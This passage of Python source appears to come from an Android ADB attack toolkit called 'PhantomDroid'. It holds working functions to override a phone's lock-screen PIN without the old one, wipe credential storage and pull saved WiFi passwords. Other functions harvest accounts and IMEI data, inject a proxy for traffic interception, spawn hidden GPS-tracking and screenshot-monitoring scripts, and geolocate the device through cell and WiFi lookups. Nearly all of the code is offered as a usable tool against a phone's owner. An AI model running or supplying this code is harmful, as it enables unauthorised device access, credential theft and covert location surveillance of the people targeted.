        return True, f"Turbo Adaptive Brute-Forcer launched for {pin_length}-digit PIN!"
    except Exception as e:
        return False, f"Failed to launch turbo brute-forcer: {str(e)}"

def direct_pin_override(new_pin, device_id=None):
    """Attempts to directly set a new PIN via locksettings without knowing the old one."""
    # This works on some Android versions where ADB has CHANGE_COMPONENT_ENABLED_STATE privilege
    args = ["-s", device_id, "shell", "locksettings", "set-pin", "--", new_pin] if device_id else ["shell", "locksettings", "set-pin", "--", new_pin]
    stdout, stderr, code = run_adb_command(args)
    
    if code == 0 and "Error" not in stdout:
        return True, f"PIN Override successful! New PIN is: {new_pin}. Try unlocking now."
    
    # Fallback: Try without old-pin flag (some AOSP builds)
    args2 = ["-s", device_id, "shell", "locksettings", "set-pin", new_pin] if device_id else ["shell", "locksettings", "set-pin", new_pin]
    stdout2, stderr2, code2 = run_adb_command(args2)
    if code2 == 0 and "Error" not in stdout2:
        return True, f"PIN Override successful (fallback method)! New PIN is: {new_pin}."
    
    return False, f"Direct PIN Override failed (requires old PIN or specific Android version): {stderr or stdout}"

def credential_wipe(device_id=None):
    """Clears Android's keychain credential storage to wipe stored PIN/credential data."""
    # Clear the keychain (credential storage system)
    args1 = ["-s", device_id, "shell", "pm", "clear", "com.android.keychain"] if device_id else ["shell", "pm", "clear", "com.android.keychain"]
    s1, r1, c1 = run_adb_command(args1)
    
    # Also attempt to clear settings storage which holds lock screen config
    args2 = ["-s", device_id, "shell", "pm", "clear", "com.android.settings"] if device_id else ["shell", "pm", "clear", "com.android.settings"]
    s2, r2, c2 = run_adb_command(args2)
    
    # Reboot to apply
    args3 = ["-s", device_id, "shell", "reboot"] if device_id else ["shell", "reboot"]
    run_adb_command(args3)
    
    if c1 == 0:
        return True, "Credential Wipe successful! Device is rebooting... Try swiping screen after reboot."
    return False, f"Credential Wipe failed (may need root): {r1}"

def adb_keepalive(interval=5, device_id=None):
    """Spawns a keepalive daemon in a new window to maintain ADB connection."""
    script_name = "adb_keepalive.py"
    device_arg = f'"{device_id}"' if device_id else 'None'

    script_content = f"""
import subprocess
import time
import sys
from datetime import datetime

device_id = {device_arg}
interval = {interval}

def ping(device_id):
    cmd = ["adb"]
    if device_id:
        cmd += ["-s", device_id]
    cmd += ["shell", "echo", "keepalive"]
    result = subprocess.run(cmd, capture_output=True, text=True, encoding='utf-8', errors='replace')
    return result.returncode == 0

print("======================================================")
print("       [ ADB KEEPALIVE DAEMON ACTIVE ]                ")
print("======================================================")
print(f"Target  : {{device_id or 'Default Device'}}")
print(f"Interval: {{interval}} seconds")
print("Pinging device to maintain ADB connection...")
print("Press Ctrl+C to stop the daemon.")
print("======================================================\\n")

success = 0
fail = 0
while True:
    now = datetime.now().strftime("%H:%M:%S")
    ok = ping(device_id)
    if ok:
        success += 1
        status = "[OK]"
    else:
        fail += 1
        status = "[FAIL] Device may have disconnected!"
    print(f"[{{now}}] {{status}} Pings: OK={{success}} FAIL={{fail}}   ", end="\\r")
    sys.stdout.flush()
    time.sleep(interval)
"""
    try:
        with open(script_name, 'w', encoding='utf-8') as f:
            f.write(script_content)
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c",
                "title CONNECT BRIDGE: ADB Keepalive Daemon && python " + script_name],
                shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "ADB Keepalive", "-e", "python3 " + script_name])
        return True, f"Keepalive daemon spawned! Pinging every {interval} seconds to keep ADB alive."
    except Exception as e:
        return False, f"Failed to launch keepalive: {str(e)}"

def fastboot_bridge(action, extra_arg=None, device_id=None):
    """Sends fastboot commands: reboot to bootloader, list devices, or boot a recovery image."""
    if action == "reboot":
        args = ["-s", device_id, "reboot", "bootloader"] if device_id else ["reboot", "bootloader"]
        stdout, stderr, code = run_adb_command(args)
        if code == 0:
            return True, "Device is rebooting to Fastboot/Bootloader mode..."
        return False, f"Failed to reboot to fastboot: {stderr}"

    elif action == "devices":
        try:
            result = subprocess.run(["fastboot", "devices"],
                capture_output=True, text=True, encoding='utf-8', errors='replace')
            if result.stdout.strip():
                return True, f"Fastboot devices detected:\n{result.stdout.strip()}"
            return True, "No devices found in fastboot mode. Ensure device is in bootloader/fastboot mode."
        except FileNotFoundError:
            return False, "fastboot not found. Install Android Platform Tools and add to PATH."
        except Exception as e:
            return False, str(e)

    elif action == "boot_recovery":
        if not extra_arg or not os.path.exists(extra_arg):
            return False, "TWRP/Recovery image file not found. Provide a valid path to the .img file."
        try:
            result = subprocess.run(["fastboot", "boot", extra_arg],
                capture_output=True, text=True, encoding='utf-8', errors='replace')
            if result.returncode == 0:
                return True, f"Booting recovery image: {extra_arg}. Device will boot TWRP temporarily (no install)."
            return False, f"Failed to boot recovery: {result.stderr}"
        except FileNotFoundError:
            return False, "fastboot not found. Install Android Platform Tools and add to PATH."
        except Exception as e:
            return False, str(e)

    elif action == "oem_unlock":
        try:
            # Try both modern and legacy unlock commands
            result = subprocess.run(["fastboot", "flashing", "unlock"],
                capture_output=True, text=True, encoding='utf-8', errors='replace')
            if result.returncode == 0:
                return True, "OEM Unlock sent! Confirm on device screen if prompted. WARNING: This will wipe the device!"
            # Fallback for older devices
            result2 = subprocess.run(["fastboot", "oem", "unlock"],
                capture_output=True, text=True, encoding='utf-8', errors='replace')
            if result2.returncode == 0:
                return True, "OEM Unlock (legacy) sent! WARNING: This will wipe the device!"
            return False, f"OEM Unlock failed: {result.stderr}"
        except FileNotFoundError:
            return False, "fastboot not found. Install Android Platform Tools and add to PATH."
        except Exception as e:
            return False, str(e)

    return False, "Unknown fastboot action."

def wireless_pairing_assistant(ip, pair_port, pair_code, device_id=None):
    """Performs wireless ADB pairing (Android 11+) and then connects."""
    # Step 1: Pair
    pair_addr = f"{ip}:{pair_port}"
    try:
        pair_result = subprocess.run(
            ["adb", "pair", pair_addr, pair_code],
            capture_output=True, text=True, encoding='utf-8', errors='replace', timeout=15
        )
        if "Successfully paired" in pair_result.stdout or pair_result.returncode == 0:
            return True, f"Pairing successful with {pair_addr}!\nNow use Option [02] Select Device or run: adb connect {ip}:5555"
        return False, f"Pairing failed: {pair_result.stdout} {pair_result.stderr}"
    except subprocess.TimeoutExpired:
        return False, "Pairing timed out. Ensure the pairing code is still visible on the device screen."
    except FileNotFoundError:
        return False, "ADB not found in PATH."
    except Exception as e:
        return False, str(e)

def continuous_screen_monitor(interval, output_dir, device_id=None):
    """Spawns a screen monitor that takes screenshots every X seconds."""
    script_name = "screen_monitor.py"
    device_arg = f'"{device_id}"' if device_id else 'None'
    script_content = f"""
import subprocess
import time
import os
import sys
from datetime import datetime

device_id = {device_arg}
interval = {interval}
output_dir = r"{output_dir}"

if not os.path.exists(output_dir):
    os.makedirs(output_dir)

def run_adb(args, capture=False):
    cmd = ["adb"]
    if device_id: cmd += ["-s", device_id]
    cmd += args
    if capture:
        r = subprocess.run(cmd, capture_output=True, text=True, encoding='utf-8', errors='replace')
        return r.stdout + r.stderr, r.returncode
    subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return "", 0

print("======================================================")
print("     [ CONTINUOUS SCREEN MONITOR ACTIVE ]            ")
print("======================================================")
print(f"Output : {{output_dir}}")
print(f"Interval: {{interval}} seconds")
print("Press Ctrl+C to stop.")
print("======================================================\\n")

count = 0
while True:
    now = datetime.now().strftime("%Y%m%d_%H%M%S")
    remote = f"/sdcard/monitor_{{now}}.png"
    local  = os.path.join(output_dir, f"screen_{{now}}.png")
    run_adb(["shell", "screencap", "-p", remote])
    run_adb(["pull", remote, local])
    run_adb(["shell", "rm", remote])
    count += 1
    print(f"[{{datetime.now().strftime('%H:%M:%S')}}] Captured frame {{count}} -> {{local}}   ", end="\\r")
    sys.stdout.flush()
    time.sleep(interval)
"""
    try:
        with open(script_name, 'w', encoding='utf-8') as f:
            f.write(script_content)
        if os.name == 'nt':
            subprocess.Popen(["start", "cmd", "/c",
                f"title INTEL OPS: Screen Monitor && python {script_name}"], shell=True)
        else:
            subprocess.Popen(["xterm", "-T", "Screen Monitor", "-e", f"python3 {script_name}"])
        return True, f"Screen Monitor spawned! Saving frames to '{output_dir}' every {interval}s."
    except Exception as e:
        return False, str(e)

def extract_wifi_passwords(local_path, device_id=None):
    """Extracts saved WiFi passwords from WifiConfigStore.xml (may need root)."""
    results = []
    # Method 1: Modern Android (root path)
    args_root = ["-s", device_id, "shell", "su", "-c",
        "cat /data/misc/wifi/WifiConfigStore.xml"] if device_id else [
        "shell", "su", "-c", "cat /data/misc/wifi/WifiConfigStore.xml"]
    stdout, stderr, code = run_adb_command(args_root)

    if code == 0 and "SSID" in stdout:
        results.append("=== ROOT METHOD (WifiConfigStore.xml) ===\n")
        results.append(stdout)
    else:
        # Method 2: Legacy Android (no root needed on older devices)
        args_legacy = ["-s", device_id, "shell",
            "cat /data/misc/wifi/wpa_supplicant.conf"] if device_id else [
            "shell", "cat /data/misc/wifi/wpa_supplicant.conf"]
        stdout2, stderr2, code2 = run_adb_command(args_legacy)
        if code2 == 0 and "ssid" in stdout2.lower():
            results.append("=== LEGACY METHOD (wpa_supplicant.conf) ===\n")
            results.append(stdout2)

    if not results:
        # Method 3: Android 10+ WiFi scan (no passwords, but SSID list)
        args_scan = ["-s", device_id, "shell", "dumpsys", "wifi", "|", "grep", "SSID"] if device_id else [
            "shell", "dumpsys", "wifi"]
        stdout3, stderr3, code3 = run_adb_command(args_scan)
        if code3 == 0:
            results.append("=== SCAN METHOD (SSID only, no passwords - Android 10+) ===\n")
            ssids = [l for l in stdout3.splitlines() if "SSID" in l][:30]
            results.append("\n".join(ssids))

    if results:
        content = "\n".join(results)
        try:
            with open(local_path, 'w', encoding='utf-8') as f:
                f.write(content)
            return True, f"WiFi data extracted to {local_path}"
        except Exception as e:
            return False, f"Extraction failed: {str(e)}"
    return False, "Could not extract WiFi data. Device may need Root access."

def gps_tracker(log_path, duration, device_id=None):
    """Spawns a GPS location tracker using 6 fallback methods for maximum success."""
    script_name = "gps_tracker.py"
    device_arg = f'"{device_id}"' if device_id else 'None'
    script_content = f"""
import subprocess
import time
import re
import os
import json
from datetime import datetime

device_id = {device_arg}
log_path = r"{log_path}"
duration = {duration}

def run_adb(args, timeout=8):
    cmd = ["adb"]
    if device_id: cmd += ["-s", device_id]
    cmd += args
    try:
        r = subprocess.run(cmd, capture_output=True, text=True,
                           encoding='utf-8', errors='replace', timeout=timeout,
                           creationflags=subprocess.CREATE_NO_WINDOW)
        return r.stdout + r.stderr
    except Exception as e:
        return ""

def method_dumpsys_location():
    \"\"\"Method 1: Full dumpsys location — try multiple patterns.\"\"\"
    out = run_adb(["shell", "dumpsys", "location"])
    patterns = [
        r"(?:Location|last known location)[^\\n]*lat(?:itude)?[=: ]+(-?[\\d.]+).*?lon(?:gitude)?[=: ]+(-?[\\d.]+)",
        r"(-?\\d{{1,3}}\\.\\d{{4,}})\\s*,\\s*(-?\\d{{1,3}}\\.\\d{{4,}})",
        r"lat[=: ]+(-?[\\d.]+)\\D+lon(?:g)?[=: ]+(-?[\\d.]+)",
        r"Latitude:\\s*(-?[\\d.]+).*?Longitude:\\s*(-?[\\d.]+)",
        r"latitude=(-?[\\d.]+).*?longitude=(-?[\\d.]+)",
    ]
    for pat in patterns:
        m = re.search(pat, out, re.IGNORECASE | re.DOTALL)
        if m:
            try:
                la, lo = float(m.group(1)), float(m.group(2))
                if -90 <= la <= 90 and -180 <= lo <= 180 and (abs(la) > 0.001 or abs(lo) > 0.001):
                    return la, lo, "GPS/Network (dumpsys location)"
            except:
                pass
    # Also try individual lat/lon scan across all lines
    lat, lon = None, None
    for line in out.splitlines():
        if lat is None:
            m = re.search(r"lat(?:itude)?[=: ]+(-?[\\d.]+)", line, re.IGNORECASE)
            if m:
                try: lat = float(m.group(1))
                except: pass
        if lon is None:
            m = re.search(r"lon(?:g(?:itude)?)?[=: ]+(-?[\\d.]+)", line, re.IGNORECASE)
            if m:
                try: lon = float(m.group(1))
                except: pass
        if lat and lon:
            if -90 <= lat <= 90 and -180 <= lon <= 180:
                return lat, lon, "GPS (dumpsys scan)"
    return None, None, None

def method_gps_direct():
    \"\"\"Method 2: Direct GPS status from location providers.\"\"\"
    out = run_adb(["shell", "dumpsys", "location", "gps"])
    m = re.search(r"(-?\\d{{1,3}}\\.\\d{{5,}}).*?(-?\\d{{1,3}}\\.\\d{{5,}})", out, re.DOTALL)
    if m:
        try:
            la, lo = float(m.group(1)), float(m.group(2))
            if -90 <= la <= 90 and -180 <= lo <= 180:
                return la, lo, "GPS (direct provider)"
        except:
            pass
    return None, None, None

def method_telephony_cell():
    \"\"\"Method 3: Cell tower location via telephony (works without GPS).\"\"\"
    out = run_adb(["shell", "dumpsys", "telephony.registry"])
    m = re.search(r"mCellLocation.*?lat(?:itude)?[=: ]+(-?[\\d.]+).*?lon(?:gitude)?[=: ]+(-?[\\d.]+)", out, re.IGNORECASE | re.DOTALL)
    if m:
        try:
            la, lo = float(m.group(1)), float(m.group(2))
            if -90 <= la <= 90 and -180 <= lo <= 180:
                return la, lo, "Cell Tower (telephony)"
        except:
            pass
    return None, None, None

def method_netstats():
    \"\"\"Method 4: Network-based location from connectivity.\"\"\"
    out = run_adb(["shell", "dumpsys", "connectivity"])
    m = re.search(r"(-?\\d{{1,3}}\\.\\d{{5,}}).*?(-?\\d{{1,3}}\\.\\d{{5,}})", out, re.DOTALL)
    if m:
        try:
            la, lo = float(m.group(1)), float(m.group(2))
            if -90 <= la <= 90 and -180 <= lo <= 180 and (abs(la) + abs(lo)) > 0.01:
                return la, lo, "Network (connectivity)"
        except:
            pass
    return None, None, None

def method_lastknown_all():
    \"\"\"Method 5: Query every provider's last known location via adb shell.\"\"\"
    for provider in ["gps", "network", "fused", "passive"]:
        out = run_adb(["shell", "content", "query",
                       "--uri", "content://com.google.android.gsf.gservices/prefix",
                       "--projection", "value"])
        # simpler: try reading last known from LocationManager
        out2 = run_adb(["shell", "dumpsys", "location", "|", "grep", "-A2", provider])
        m = re.search(r"(-?\\d{{1,3}}\\.\\d{{4,}})[, ]+(-?\\d{{1,3}}\\.\\d{{4,}})", out2)
        if m:
            try:
                la, lo = float(m.group(1)), float(m.group(2))
                if -90 <= la <= 90 and -180 <= lo <= 180:
                    return la, lo, f"LastKnown ({{provider}})"
            except:
                pass
    return None, None, None

def method_google_api():
    \"\"\"Method 6: Pull lat/lon from Google Maps cached data in databases.\"\"\"
    # Try Maps history sqlite (needs root or unlocked)
    for db_path in [
        "/data/data/com.google.android.apps.maps/databases/gmm_storage.db",
        "/data/data/com.google.android.gms/databases/locations.db",
    ]:
        out = run_adb(["shell", "su", "-c",
                       f"sqlite3 {{db_path}} 'select value from google_settings where name=\\"last_known_location\\"'"])
        m = re.search(r"(-?[\\d.]+)[, ]+(-?[\\d.]+)", out)
        if m:
            try:
                la, lo = float(m.group(1)), float(m.group(2))
                if -90 <= la <= 90 and -180 <= lo <= 180:
                    return la, lo, "Google Maps DB (root)"
            except:
                pass
    return None, None, None

def get_best_location():
    \"\"\"Try all methods in priority order, return best result.\"\"\"
    methods = [
        method_dumpsys_location,
        method_gps_direct,
        method_telephony_cell,
        method_netstats,
        method_lastknown_all,
        method_google_api,
    ]
    for fn in methods:
        try:
            la, lo, src = fn()
            if la is not None and lo is not None:
                return la, lo, src
        except:
            pass
    return None, None, None

def get_location_context():
    \"\"\"Get extra context: network type, WiFi BSSID, cell ID.\"\"\"
    ctx = {{}}
    wifi = run_adb(["shell", "dumpsys", "wifi", "|", "grep", "-E", "SSID|BSSID|freq|rssi"])
    m_ssid = re.search(r'SSID:\\s*(.+)', wifi)
    m_bssid = re.search(r'BSSID:\\s*(([0-9a-f]{{2}}:?){{6}})', wifi, re.IGNORECASE)
    m_rssi = re.search(r'rssi:\\s*(-?\\d+)', wifi)
    if m_ssid: ctx["WIFI_SSID"] = m_ssid.group(1).strip()[:30]
    if m_bssid: ctx["WIFI_BSSID"] = m_bssid.group(1).strip()
    if m_rssi: ctx["WIFI_RSSI"] = m_rssi.group(1) + " dBm"
    cell = run_adb(["shell", "dumpsys", "telephony.registry"])
    m_mcc = re.search(r"mMcc[=: ]+([\\d]+)", cell)
    m_mnc = re.search(r"mMnc[=: ]+([\\d]+)", cell)
    if m_mcc: ctx["CELL_MCC"] = m_mcc.group(1)
    if m_mnc: ctx["CELL_MNC"] = m_mnc.group(1)
    return ctx

print("=" * 60)
print("     [ GPS LOCATION TRACKER — MULTI-METHOD ENGINE ]     ")
print("=" * 60)
print(f"Log file : {{log_path}}")
print(f"Duration : {{duration}}s  |  6-Method Fallback Active")
print(f"Device   : {{device_id or 'default'}}")
print("=" * 60)
print()
print("[*] Methods: dumpsys → gps_direct → cell_tower →")
print("             net_stats → lastknown → google_db")
print()

start = time.time()
fix_count = 0

with open(log_path, 'w', encoding='utf-8') as f:
    f.write("TIMESTAMP,LATITUDE,LONGITUDE,SOURCE,WIFI_SSID,CELL_MCC,MAPS_LINK\\n")
    
    while time.time() - start < duration:
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        lat, lon, src = get_best_location()
        
        if lat and lon:
            fix_count += 1
            ctx = get_location_context()
            maps = f"https://maps.google.com/?q={{lat}},{{lon}}"
            wifi_ssid = ctx.get("WIFI_SSID", "N/A")
            cell_mcc  = ctx.get("CELL_MCC", "N/A")
            rssi      = ctx.get("WIFI_RSSI", "")
            
            line = f"{{now}},{{lat}},{{lon}},{{src}},{{wifi_ssid}},{{cell_mcc}},{{maps}}"
            f.write(line + "\\n")
            f.flush()
            
            # Auto-update Web Dashboard 2D Map & TUI 3D Globe
            map_data = {{
                "lat": lat, "lon": lon, "acc": 50,
                "label": "LIVE TARGET TRACKING",
                "source": f"{{src}} | WiFi: {{wifi_ssid}}",
                "timestamp": now
            }}
            try:
                with open("map_data.json", "w", encoding="utf-8") as f_map:
                    json.dump(map_data, f_map)
                
                # Auto-launch the beautiful web dashboard on the first fix!
                if fix_count == 1:
                    print(f"\\n[!] 2D & 3D GEO ENGINE TRIGGERED! Auto-launching Web Dashboard...")
                    if os.name == 'nt':
                        os.system("start geo_trace_map.html")
                    else:
                        os.system("xdg-open geo_trace_map.html")
            except:
                pass
            
            print(f"[{{now}}] FIX #{{fix_count}}")
            print(f"  LAT = {{lat:.6f}}   LON = {{lon:.6f}}")
            print(f"  SRC : {{src}}")
            if wifi_ssid != "N/A": print(f"  WiFi: {{wifi_ssid}} ({{rssi}})")
            print(f"  MAP : {{maps}}")
            print()
        else:
            elapsed = int(time.time() - start)
            remain  = duration - elapsed
            print(f"[{{now}}] No fix yet — trying all 6 methods... ({{remain}}s remaining)")
            print(f"  [!] Tip: Enable Location in device Settings for faster fix.")
        
        time.sleep(5)

print()
print("=" * 60)
print(f"[+] Session complete. {{fix_count}} location fixes recorded.")
print(f"[+] Log saved: {{log_path}}")
print("=" * 60)
input("\\nPress Enter to exit...")
"""
    try:
        with open(script_name, 'w', encoding='utf-8') as f:
            f.write(script_content)
        if os.name == 'nt':
            subprocess.Popen(
                ["start", "cmd", "/c",
                 f"title INTEL OPS: GPS Multi-Method Tracker && python {script_name}"],
                shell=True
            )
        else:
            subprocess.Popen(["xterm", "-T", "GPS Multi-Method Tracker",
                              "-e", f"python3 {script_name}"])
        return True, f"GPS Multi-Method Tracker spawned! 6-fallback engine active. Logging to '{log_path}' for {duration}s."
    except Exception as e:
        return False, str(e)



def account_harvester(local_path, device_id=None):
    """Dumps all accounts registered on the device via dumpsys account."""
    args = ["-s", device_id, "shell", "dumpsys", "account"] if device_id else ["shell", "dumpsys", "account"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, f"Failed to harvest accounts: {stderr}"
    # Parse and filter meaningful account lines
    lines = stdout.splitlines()
    accounts = [l.strip() for l in lines if any(k in l.lower() for k in
        ["account", "type", "name", "gmail", "google", "facebook", "instagram", "email", "@"])]
    output = "\n".join(accounts) if accounts else stdout
    try:
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write(output)
        return True, f"Account data harvested to {local_path} ({len(accounts)} entries found)"
    except Exception as e:
        return False, f"Failed to save: {str(e)}"

def inject_proxy(proxy_ip, proxy_port, device_id=None):
    """Injects a proxy server into the device's global network settings."""
    proxy_str = f"{proxy_ip}:{proxy_port}"
    args = ["-s", device_id, "shell", "settings", "put", "global", "http_proxy", proxy_str] if device_id else [
        "shell", "settings", "put", "global", "http_proxy", proxy_str]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, f"Proxy INJECTED! All HTTP traffic now routed through {proxy_str}. Start mitmproxy/Burp Suite on your PC."
    return False, f"Failed to inject proxy: {stderr}"

def remove_proxy(device_id=None):
    """Removes the injected proxy from the device."""
    args = ["-s", device_id, "shell", "settings", "put", "global", "http_proxy", ":0"] if device_id else [
        "shell", "settings", "put", "global", "http_proxy", ":0"]
    stdout, stderr, code = run_adb_command(args)
    if code == 0:
        return True, "Proxy REMOVED. Device network traffic is direct again."
    return False, f"Failed to remove proxy: {stderr}"

# ============================================================
# PHASE 10: GEO TRACE — LOCATION INTELLIGENCE SUITE
# ============================================================

def geo_extract_imei(device_id=None):
    """Extract IMEI, serial number, and device identifiers from the connected device."""
    results = {}
    # Method 1: service call iphonesubinfo 1 (IMEI)
    args1 = ["-s", device_id, "shell", "service", "call", "iphonesubinfo", "1"] if device_id else ["shell", "service", "call", "iphonesubinfo", "1"]
    stdout1, _, code1 = run_adb_command(args1)
    if code1 == 0 and stdout1:
        import re as _re
        hex_parts = _re.findall(r"'([^']+)'", stdout1)
        imei_raw = ''.join(hex_parts).replace('.', '').strip()
        if imei_raw:
            results['IMEI (Parsed)'] = imei_raw

    # Method 2: getprop for serial and sim info
    props = {
        'Serial Number': 'ro.serialno',
        'Product Model': 'ro.product.model',
        'Brand': 'ro.product.brand',
        'Android Version': 'ro.build.version.release',
        'Build ID': 'ro.build.id',
    }
    for label, prop in props.items():
        args = ["-s", device_id, "shell", "getprop", prop] if device_id else ["shell", "getprop", prop]
        out, _, c = run_adb_command(args)
        if c == 0 and out.strip():
            results[label] = out.strip()

    # Method 3: dumpsys telephony for operator + MCC/MNC
    args3 = ["-s", device_id, "shell", "dumpsys", "telephony.registry"] if device_id else ["shell", "dumpsys", "telephony.registry"]
    stdout3, _, code3 = run_adb_command(args3)
    if code3 == 0:
        import re as _re
        mcc = _re.search(r'mMcc=(\d+)', stdout3)
        mnc = _re.search(r'mMnc=(\d+)', stdout3)
        op  = _re.search(r'mNetworkOperatorName=([^\n]+)', stdout3)
        if mcc: results['MCC (Country Code)'] = mcc.group(1)
        if mnc: results['MNC (Network Code)'] = mnc.group(1)
        if op:  results['Network Operator'] = op.group(1).strip()

    if results:
        output = "\n".join(f"  {k}: {v}" for k, v in results.items())
        return True, f"Device Identifiers Extracted:\n{output}"
    return False, "Could not extract device identifiers. Ensure ADB is authorized."

def geo_cell_locate(device_id=None):
    """Extracts cell tower info for triangulation via dumpsys telephony."""
    import re as _re
    args = ["-s", device_id, "shell", "dumpsys", "telephony.registry"] if device_id else ["shell", "dumpsys", "telephony.registry"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, None, f"Failed: {stderr}"

    results = {}
    patterns = {
        'MCC': r'mMcc=(\d+)',
        'MNC': r'mMnc=(\d+)',
        'LAC': r'mLac=(\d+)',
        'CID': r'mCid=(\d+)',
        'Signal Strength (dBm)': r'mDbm=(-?\d+)',
        'Network Type': r'mNetworkType=(\d+)',
        'Operator': r'mNetworkOperatorName=([^\n]+)',
    }
    for label, pattern in patterns.items():
        m = _re.search(pattern, stdout)
        if m:
            results[label] = m.group(1).strip()

    if results:
        summary = "\n".join(f"  {k}: {v}" for k, v in results.items())
        return True, results, f"Cell Tower Data Captured:\n{summary}\n\n[!] Use OpenCelliD API with MCC+MNC+LAC+CID for exact coordinates."
    return False, None, "Could not read cell tower data. Ensure device has SIM and is registered on a network."

def geo_wifi_locate(device_id=None):
    """Scans nearby WiFi BSSIDs from device and attempts geolocation via Mozilla API."""
    import re as _re, json as _json, urllib.request as _req
    args = ["-s", device_id, "shell", "dumpsys", "wifi"] if device_id else ["shell", "dumpsys", "wifi"]
    stdout, stderr, code = run_adb_command(args)
    if code != 0:
        return False, None, f"Failed: {stderr}"

    # Extract BSSID + signal
    bssids = _re.findall(r'BSSID: ([0-9a-fA-F:]{17}).*?level=(-?\d+)', stdout, _re.DOTALL)
    if not bssids:
        bssids_alt = _re.findall(r'([0-9a-fA-F]{2}(?::[0-9a-fA-F]{2}){5})', stdout)
        bssids = [(b, "-70") for b in bssids_alt[:5]]

    if not bssids:
        return False, None, "No WiFi BSSIDs found. Ensure WiFi is enabled on the device."

    # Build Mozilla Location Service API payload
    wifi_list = [{"macAddress": b[0], "signalStrength": int(b[1])} for b in bssids[:10]]
    payload = _json.dumps({"wifiAccessPoints": wifi_list}).encode('utf-8')

    try:
        req = _req.Request(
            "https://location.services.mozilla.com/v1/geolocate?key=test",
            data=payload,
            headers={"Content-Type": "application/json"},
            method="POST"
        )
        with _req.urlopen(req, timeout=10) as resp:
            data = _json.loads(resp.read().decode('utf-8'))
            lat = data['location']['lat']
            lon = data['location']['lng']
            acc = data.get('accuracy', 100)
            return True, (lat, lon, acc), f"WiFi Geolocation SUCCESS!\n  Latitude : {lat}\n  Longitude: {lon}\n  Accuracy : {acc}m"
    except Exception as e:
        bssid_str = "\n".join(f"  {b[0]} (signal: {b[1]} dBm)" for b in bssids[:5])
        return False, None, f"WiFi scan found BSSIDs but API call failed: {str(e)}\nBSSIDs Found:\n{bssid_str}"

def geo_phone_lookup(phone_number):
    """Performs a basic phone number region and operator lookup."""
    import re as _re
    number = _re.sub(r'\D', '', phone_number)
    
    # Country code database
    cc_map = {
        '62': ('Indonesia', 'ID'), '1': ('USA/Canada', 'US'),
        '44': ('United Kingdom', 'GB'), '61': ('Australia', 'AU'),
        '86': ('China', 'CN'), '91': ('India', 'IN'),
        '7': ('Russia', 'RU'), '49': ('Germany', 'DE'),
        '33': ('France', 'FR'), '81': ('Japan', 'JP'),
        '82': ('South Korea', 'KR'), '55': ('Brazil', 'BR'),
        '60': ('Malaysia', 'MY'), '65': ('Singapore', 'SG'),
        '63': ('Philippines', 'PH'), '66': ('Thailand', 'TH'),
        '84': ('Vietnam', 'VN'), '92': ('Pakistan', 'PK'),
        '880': ('Bangladesh', 'BD'), '94': ('Sri Lanka', 'LK'),
    }
    
    country = "Unknown"
    country_code = "??"
    matched_prefix = ""
    
    # Try 3-digit prefix first, then 2, then 1
    for length in [3, 2, 1]:
        prefix = number[:length]
        if prefix in cc_map:
            country, country_code = cc_map[prefix]
            matched_prefix = prefix
            break

    # Indonesia-specific operator detection
    operator = "Unknown"
    if matched_prefix == '62':
        local = number[2:]
        op_map = {
            ('811','812','813','821','822','823','851','852','853'): 'Telkomsel',
            ('814','815','816','855','856','857','858'): 'Indosat Ooredoo',
            ('817','818','819','859','877','878'): 'XL Axiata',
            ('831','832','833','838'): 'Axis',
            ('895','896','897','898','899'): 'Three (3)',
            ('881','882','883','884','885','886','887','888','889'): 'Smartfren',
        }
        for prefixes, op_name in op_map.items():
            if any(local.startswith(p[1:]) for p in prefixes):
                operator = op_name
                break

    result = (
        f"Phone Number Analysis:\n"
        f"  Number       : +{number}\n"
        f"  Country      : {country} ({country_code})\n"
        f"  Country Code : +{matched_prefix}\n"
        f"  Operator     : {operator}\n"
        f"  Format Valid : {'Yes' if len(number) >= 10 else 'No (too short)'}\n\n"
        f"[!] Exact GPS coordinates require carrier-level access or OSINT APIs.\n"
        f"    For deeper lookup: try https://www.truecaller.com or https://numverify.com"
    )
    return True, result

def geo_launch_map(lat, lon, accuracy=100, label="TARGET", source="PhantomDroid GEO TRACE"):
    """Generates a stunning 2D Leaflet Map + 3D Globe visualization and opens in browser."""
    html_file = os.path.join(os.path.dirname(os.path.abspath(__file__)), "geo_trace_map.html")
    
    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>PhantomDroid :: GEO TRACE</title>
<link rel="stylesheet" href="https://unpkg.com/leaflet@1.9.4/dist/leaflet.css"/>
<script src="https://unpkg.com/leaflet@1.9.4/dist/leaflet.js"></script>
<script src="https://unpkg.com/three@0.160.0/build/three.min.js"></script>
<style>
  @import url('https://fonts.googleapis.com/css2?family=Share+Tech+Mono&family=Orbitron:wght@400;700;900&display=swap');
  *{{margin:0;padding:0;box-sizing:border-box;}}
  body{{background:#030a0f;color:#00ff88;font-family:'Share Tech Mono',monospace;overflow:hidden;height:100vh;display:flex;flex-direction:column;}}
  
  /* SCANLINE OVERLAY */
  body::before {{
    content: " "; display: block; position: absolute; top: 0; left: 0; bottom: 0; right: 0;
    background: linear-gradient(rgba(18, 16, 16, 0) 50%, rgba(0, 0, 0, 0.25) 50%), linear-gradient(90deg, rgba(255, 0, 0, 0.06), rgba(0, 255, 0, 0.02), rgba(0, 0, 255, 0.06));
    z-index: 9999; background-size: 100% 2px, 3px 100%; pointer-events: none;
  }}

  #topbar{{background:linear-gradient(90deg,#000d1a,#0a0000,#000d1a);border-bottom:2px solid #ff0033aa;padding:10px 20px;display:flex;align-items:center;justify-content:space-between;flex-shrink:0;box-shadow:0 0 20px #ff003344;}}
  #topbar h1{{font-family:'Orbitron',monospace;color:#ff0033;font-size:22px;letter-spacing:5px;text-shadow:0 0 20px #ff0033, 0 0 40px #ff0033;animation:blink 1.5s infinite;}}
  @keyframes blink {{ 0%{{opacity:1;}} 50%{{opacity:0.6;}} 100%{{opacity:1;}} }}
  
  .coord-badge{{background:#1a0000;border:1px solid #ff0033;border-radius:4px;padding:6px 15px;font-size:12px;color:#ff3333;font-weight:bold;letter-spacing:1px;box-shadow:inset 0 0 10px #ff003355;}}
